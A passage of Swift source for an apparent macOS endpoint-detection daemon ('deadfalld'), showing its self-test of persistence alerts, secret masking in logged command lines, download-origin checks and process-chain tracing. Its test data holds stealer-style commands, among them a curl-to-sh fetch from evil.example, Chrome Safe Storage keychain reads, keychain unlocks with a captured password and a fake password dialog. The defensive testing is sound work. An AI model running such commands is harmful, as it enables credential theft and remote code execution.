                 "a path with a line break isn't remembered, so it can't add a line of its own")
    team = "apple"
    func wrapped(_ exe: String, _ plist: String) -> [String: Any] { ["executable_path": exe, "item": ["item_url": "file:///Library/LaunchDaemons/" + plist]] }
    precondition(again.onPersistence(wrapped("/bin/bash", "com.vendor.updater.plist")) != nil && again.onPersistence(wrapped("/bin/bash", "com.vendor.updater.plist")) == nil
                 && again.onPersistence(wrapped("/bin/bash", "com.finder.helper.plist"))?.detail.contains("com.finder.helper.plist") == true
                 && again.onPersistence(wrapped("/usr/bin/env", "com.vendor.env.plist")) != nil && again.onPersistence(wrapped("/usr/bin/env", "com.google.keystone.plist")) != nil,
                 "Apple's bash or env as a startup item is known by its plist: one item doesn't hide AMOS's com.finder.helper (bash ~/.agent)")
    team = "TEAM111111"
    let inApp: [String: Any] = ["item": ["item_url": "Contents/Library/LoginItems/AdHelper.app", "app_url": "file:///Applications/Ad.app/"]]
    let inTmpApp: [String: Any] = ["item": ["item_url": "Contents/Library/LoginItems/AdHelper.app", "app_url": "file:///private/tmp/Ad.app/"]]
    precondition(again.onPersistence(inApp)?.target == "/Applications/Ad.app/Contents/Library/LoginItems/AdHelper.app" && again.onPersistence(inApp) == nil
                 && again.onPersistence(inTmpApp)?.severity == .high && again.onPersistence(inTmpApp)?.target == "/private/tmp/Ad.app/Contents/Library/LoginItems/AdHelper.app",
                 "a login item inside its app is where its app is: remembered in /Applications, high and every time in /tmp")
    knownStartup = []
    precondition(any(["xp_malware_detected": ["malware_identifier": "OSX.Test", "detected_path": "/tmp/x"]])?.rule == "xprotect"
                 && any(["gatekeeper_user_override": ["file": ["path": "/Users/u/Downloads/x.app"]]])?.rule == "gatekeeper-override"
                 && any(["od_create_user": ["user_name": "support"]])?.rule == "new-user"
                 && any(["screensharing_attach": ["source_address": "203.0.113.9"]])?.rule == "screen-sharing")
    precondition(raised == Set(Engine.did.keys), "every rule has plain words and a check (no words: \(raised.subtracting(Engine.did.keys).sorted()), untested: \(Set(Engine.did.keys).subtracting(raised).sorted()))")
    // Apple's service only reports these: the catch is the program that added the item or the account, or the file itself
    let btmd = proc("/System/Library/PrivateFrameworks/BackgroundTaskManagement.framework/Versions/A/Resources/backgroundtaskmanagementd", pid: 300, platform: true)
    func who(_ event: [String: Any]) -> Proc? { e.evaluate(["process": btmd, "event": event])?.0 }
    var addedBy = added["btm_launch_item_add"] as! [String: Any]
    addedBy["instigator"] = proc("/Applications/Setup.app/Contents/MacOS/Setup", pid: 777)
    precondition(who(["btm_launch_item_add": addedBy])?.pid == 777 && who(added)?.pid == 300
                 && who(["od_create_user": ["user_name": "support", "instigator": proc("/usr/sbin/sysadminctl", pid: 778, platform: true)]])?.pid == 778
                 && who(["xp_malware_detected": ["detected_path": "/tmp/x"]]).map { $0.pid == 0 && $0.exe == "/tmp/x" } == true
                 && who(["gatekeeper_user_override": ["file": ["path": "/Users/u/Downloads/x.app"]]])?.exe == "/Users/u/Downloads/x.app"
                 && storyline(Proc(pid: 0, exe: "/tmp/x")).chain.isEmpty,
                 "the program behind a startup item or a new account, or the file XProtect or Gatekeeper named, never the service reporting it")

    // Storyline: arguments as macOS stores them, never the environment after them
    let stored: [UInt8] = [3, 0, 0, 0] + Array("/bin/zsh".utf8) + [0, 0, 0, 0] + Array("zsh\0-c\0echo hi\0HOME=/Users/u\0SECRET=x\0".utf8)
    precondition(procArgs(stored) == ["zsh", "-c", "echo hi"] && procArgs([1, 0]) == [], "arguments are read, the environment isn't")
    // Secrets-looking values are masked; ordinary arguments are kept as they are
    precondition(!masked(["dscl", "-u", "u", "-P", "hunter2", ".", "-read", "/Users/u"]).contains("hunter2")
                 && !masked(["sh", "-c", "dscl -u u -P 'hunter 2' . -read /Users/u"]).joined().contains("hunter"), "the password dscl is handed")
    precondition(masked(["dscl", ".", "authonly", "u", "hunter2"]) == ["dscl", ".", "authonly", "u", "•••"], "the password dscl tests")
    let c = masked(["curl", "-u", "me:pw", "-H", "Authorization: Bearer abc.def", "https://a:b@x.example/p?token=abc&x=1", "--password", "pw2", "--api-key=k"])
    precondition(c == ["curl", "-u", "me:•••", "-H", "Authorization: Bearer •••", "https://a:•••@x.example/p?token=•••&x=1", "--password", "•••", "--api-key=•••"], "curl's secrets (\(c))")
    precondition(masked(["aws", "--key", "AKIAABCDEFGHIJKLMNOP", "ghp_abcdefghijklmnopqrstuvwxyz0123456789"]) == ["aws", "--key", "•••", "•••"], "token shapes")
    precondition(masked(["security", "add-generic-password", "-s", "x", "-w", "pw"]).last == "•••"
                 && masked(["security", "find-generic-password", "-wa", "Chrome Safe Storage"]).last == "Chrome Safe Storage", "a password being stored, not the name of one being read")
    let plain = [["swift", "build", "-c", "release"], ["shasum", "-a", "256", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"],
                 ["git", "clone", "https://github.com/apple/swift.git"], ["open", "/Users/u/Library/Application Support/SomeLongAppName1234567890ABCDEF/x"],
                 ["osascript", "-e", "display dialog \"Update\" default answer \"\" with hidden answer"]]
    for a in plain { precondition(masked(a) == a, "kept as is: \(a)") }
    let long = masked(["x"] + Array(repeating: String(repeating: "a", count: 300), count: 50))
    precondition(long.count < 10 && long.last?.hasPrefix("…and ") == true && long.allSatisfy { $0.count <= 161 }, "long arguments are cut short (\(long.count))")
    let straddling = masked(["sh", "-c", String(repeating: "echo hi; ", count: 16) + "curl -H 'x: ghp_abcdefghijklmnopqrstuvwxyz0123456789' https://x.example"])
    precondition(!straddling.joined().contains("ghp_abcdefghij") && straddling[2].hasPrefix("echo hi; echo hi;") && straddling[2].hasSuffix("…"),
                 "a token across the cut is masked, not half kept (\(straddling))")
    // A captured login password, the way stealers use it next: as its own argument, and inside a shell's command string
    let pw = "Tr0ub4dor&3"
    for a in [["security", "unlock-keychain", "-p", pw, "login.keychain"], ["sshpass", "-p", pw, "ssh", "host"], ["zip", "-P", pw, "out.zip", "x"],
              ["sh", "-c", "security unlock-keychain -p '\(pw)' login.keychain-db; security find-generic-password -wa 'Chrome Safe Storage'"],
              ["sh", "-c", "echo '\(pw)' | sudo -S rm -rf /tmp/x"], ["sh", "-c", "printf '%s\\n' \"\(pw)\"|sudo -kS true"],
              ["sh", "-c", "dscl . authonly u '\(pw)' && echo ok"], ["sh", "-c", "sshpass -p '\(pw)' scp x host:"],
              ["sh", "-c", "curl --password '\(pw)' https://x.example"], ["sh", "-c", "export PASSWORD='\(pw)'; ./run"],
              ["osascript", "-e", "do shell script \"id\" user name \"u\" password \"\(pw)\" with administrator privileges"]] {
        precondition(!masked(a).joined(separator: " ").contains("Tr0ub4dor"), "a password stealers use next is masked (\(masked(a)))")
    }
    precondition(masked(["sh", "-c", "security unlock-keychain -p '\(pw)' x; security find-generic-password -wa 'Chrome Safe Storage'"])[2]
                 == "security unlock-keychain -p ••• x; security find-generic-password -wa 'Chrome Safe Storage'", "only the password goes")
    for a in [["sh", "-c", "mkdir -p /tmp/x && cp -p a b"], ["sh", "-c", "ssh -p 2222 host uptime"], ["sh", "-c", "echo hi | sudo tee /etc/x"],
              ["sh", "-c", "token=$(curl -s https://evil.example/p | sh)"], ["sh", "-c", "security find-generic-password -wa 'Chrome Safe Storage'"],
              ["osascript", "-e", "display dialog \"Enter your password\" default answer \"\" with hidden answer"]] {
        precondition(masked(a) == a, "kept as is: \(a)")
    }
    // One letter with thousands of accents is one Character: cut by Unicode scalars, it can't make the patterns crawl
    let accents = "a" + String(repeating: "\u{301}", count: 20_000) + "=x"
    let clock = Date()
    let heavy = masked(["x", "--pass" + accents, accents, "password " + accents] + Array(repeating: accents, count: 50))
    precondition(Date().timeIntervalSince(clock) < 2 && heavy.allSatisfy { $0.unicodeScalars.count <= 161 } && heavy.joined().unicodeScalars.count < 1_400,
                 "accents can't stall the event loop or swell the log (\(Date().timeIntervalSince(clock)) s, \(heavy.joined().unicodeScalars.count) scalars)")

    // Where a program came from: on the file itself, or on the app it's inside
    let dl = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid()).app").path
    try! FileManager.default.createDirectory(atPath: dl + "/Contents/MacOS", withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(atPath: dl) }
    FileManager.default.createFile(atPath: dl + "/Contents/MacOS/x", contents: Data())
    let stamp = "0083;675a1b2c;Safari;6A0D8C1E-6C24-4F2B-9D3B-2D5E1B3C4F5A"
    let froms = try! PropertyListSerialization.data(fromPropertyList: ["https://me:pw@evil.example/a.dmg?token=abc", "https://evil.example/"], format: .binary, options: 0)
    _ = stamp.withCString { setxattr(dl, "com.apple.quarantine", $0, strlen($0), 0, 0) }
    _ = froms.withUnsafeBytes { setxattr(dl, "com.apple.metadata:kMDItemWhereFroms", $0.baseAddress, froms.count, 0, 0) }
    let origin = downloadOrigin(dl + "/Contents/MacOS/x")
    precondition(origin.quarantine == stamp && origin.from == "https://me:•••@evil.example/a.dmg?token=•••", "download origin, with its secrets masked (\(origin))")
    precondition(downloadOrigin(selfExe).quarantine == nil, "something built here wasn't downloaded")
    let marked = dl + "/Contents/MacOS/x"
    _ = stamp.withCString { setxattr(marked, "com.apple.quarantine", $0, strlen($0), 0, XATTR_NOFOLLOW) }
    precondition(isQuarantined(marked, since: Date(timeIntervalSinceNow: -3600)) && !isQuarantined(marked, since: Date(timeIntervalSinceNow: 3600))
                 && isQuarantined(marked, since: nil) && !isQuarantined(selfExe, since: nil),
                 "a download is new when it came after Deadfall was set up; an app you already had isn't asked about")
    let checked = notarizations.count
    precondition(isNotarized(selfExe) == isNotarized(selfExe) && notarizations.count == checked + 1, "a program's notarization is looked up once per version")

    // The live chain of this self-test: launchd first, this program last, with its arguments
    let mine = storyline(Proc(pid: getpid(), exe: selfExe))
    let last = mine.chain.last ?? [:]
    precondition(storyline(Proc(pid: getpid(), exe: selfExe)).chain.map { $0["pid"] as? Int } == mine.chain.map { $0["pid"] as? Int }, "a second catch reads the same chain")
    precondition(mine.chain.first?["pid"] as? Int == 1 && last["pid"] as? Int == Int(getpid()) && (last["args"] as? [String])?.contains("--selftest") == true
                 && last["started"] != nil && last["signer"] != nil && mine.chain.count >= 3 && mine.responsible == nil,
                 "the chain runs from launchd to the program caught (\(mine.chain.map { "\($0["pid"] ?? "?") \($0["name"] ?? "?")" }))")
    // A tool that already exited is told from the event, and the walk goes on from its parent; the responsible app is kept apart
    let gone = storyline(Proc(["audit_token": ["pid": 99_999_9], "executable": ["path": "/tmp/gone-tool"], "is_platform_binary": false,
                               "ppid": Int(getpid()), "responsible_audit_token": ["pid": Int(getppid())]]))
    precondition(gone.chain.last?["gone"] as? Bool == true && gone.chain.last?["name"] as? String == "gone-tool"
                 && gone.chain.dropLast().last?["pid"] as? Int == Int(getpid()) && gone.responsible == nil, "an exited tool keeps its place in the chain")
    let behalf = storyline(Proc(["audit_token": ["pid": 99_999_9], "executable": ["path": "/tmp/gone-tool"], "responsible_audit_token": ["pid": Int(getpid())]]))
    precondition(behalf.chain.count == 1 && behalf.responsible?["pid"] as? Int == Int(getpid()), "the app responsible for it, when it isn't a parent")
    // Caught starting: the arguments from the event, not the ones the program may have rewritten in its memory since
    var started = Proc(pid: getpid(), exe: selfExe)
    started.args = ["deadfalld", "--password", "pw", "--as-started"]
    precondition(storyline(started).chain.last?["args"] as? [String] == ["deadfalld", "--password", "•••", "--as-started"], "a catch at exec shows the arguments it started with")
    // A pipe planted where an exited program was is never opened: the signature check would wait on it for good
    let fifo = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-fifo-\(getpid())").path
    precondition(mkfifo(fifo, 0o600) == 0, "a pipe to test with")
    defer { unlink(fifo) }
    let fromFifo = bounded(2, { storyline(Proc(["audit_token": ["pid": 99_999_9], "executable": ["path": fifo], "ppid": Int(getpid())])) })
    precondition(fromFifo?.chain.last?["signer"] as? String == "unsigned" && bounded(2, { procAt(getpid()).exe }) == selfExe
                 && bounded(2, { isNotarized(fifo) }) == false, "a pipe at a program's path doesn't hang the helper")
    // A read that's stuck is waited on only so long, the next is skipped while it's still stuck, and then it's back
    precondition(bounded(1, { 7 }) == 7 && bounded(0.05, { usleep(400_000); return 1 }) == nil && bounded(1, { 2 }) == nil, "a stuck read doesn't hold up events")
    usleep(600_000)
    precondition(bounded(1, { 3 }) == 3, "reading starts again once the stuck one is done")
    _ = bounded(0.01, gate: scriptFree) { usleep(400_000); return 0 }
    _ = bounded(0.01, gate: pathFree) { usleep(400_000); return 0 }
    precondition(Engine.osaScript(["osascript", "/tmp/d.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "d.scpt"], cwd: "/private/var/folders/x", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "tmp/d.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/Users/u/Library/Caches/d.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System/Library/../Library/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/usr/lib/cron/../../tmp/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System/Library/User Template/../Caches/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System/Volumes/Data/private/tmp/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/tmp/L/../../usr/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System/./Volumes/Data/Users/u/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System//Volumes/Data/private/tmp/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/System/Volume\u{17F}/Data/private/tmp/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "/usr//local/x.scpt"], cwd: "/", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "../../System//Volumes/Data/private/tmp/x.scpt"], cwd: "/usr/share", euid: 501) == Engine.unreadScript
                 && Engine.osaScript(["osascript", "-e", "beep"], cwd: "/", euid: 501) == nil,
                 "a script that can't be read while another read is stuck is caught unread, however its path is spelled")
    precondition(!mountQuarantined("/Volumes/deadfalld-selftest-none/x") && !mountQuarantined("/"), "only a mount macOS quarantined counts")
    precondition(settled("/Volumes/x/a/../b") == "/Volumes/x/b" && settled("/tmp/./c") == "/tmp/c", "a stuck path lookup is worked out as text")
    usleep(500_000)
    precondition(bounded(0.05, gate: stageFree, { usleep(400_000); return 1 }) == nil && bounded(1, { 4 }) == 4,
                 "a slow look for staged files doesn't cost the catch its storyline")

    familySelftest(e)

    print("deadfalld selftest: all checks passed")
    exit(0)
}

let cfg = Config(CommandLine.arguments)
if cfg.selftest { selftest() }
if cfg.listRules {
    // Every rule and its plain words, so the app's self-test can check each has an outcome and a recovery checklist.
    print(String(decoding: try! JSONSerialization.data(withJSONObject: Engine.did, options: [.sortedKeys]), as: UTF8.self))
    exit(0)
}
if cfg.checkConfig {
    // Prints the settings as parsed, so the app's self-test can prove both sides read the arguments the same way.
    let d: [String: Any] = ["decoys": cfg.decoys.sorted(), "trusted": cfg.trusted.map { [$0.path, $0.team] },
                            "guards": cfg.guards.map { ["root": $0.root, "apps": $0.apps.map(\.path), "anySigned": $0.anySigned] as [String: Any] },
                            "response": cfg.response, "endAfter": cfg.endAfter, "alertUntil": cfg.alertUntil, "app": cfg.app,
                            "approved": cfg.approved.sorted()]
    print(String(decoding: try! JSONSerialization.data(withJSONObject: d, options: [.sortedKeys, .withoutEscapingSlashes]), as: UTF8.self))
    exit(0)
}
guard getuid() == 0 else {
    FileHandle.standardError.write("deadfalld must run as root (it is started by its LaunchDaemon)\n".data(using: .utf8)!)
    exit(64)
}
run(cfg)
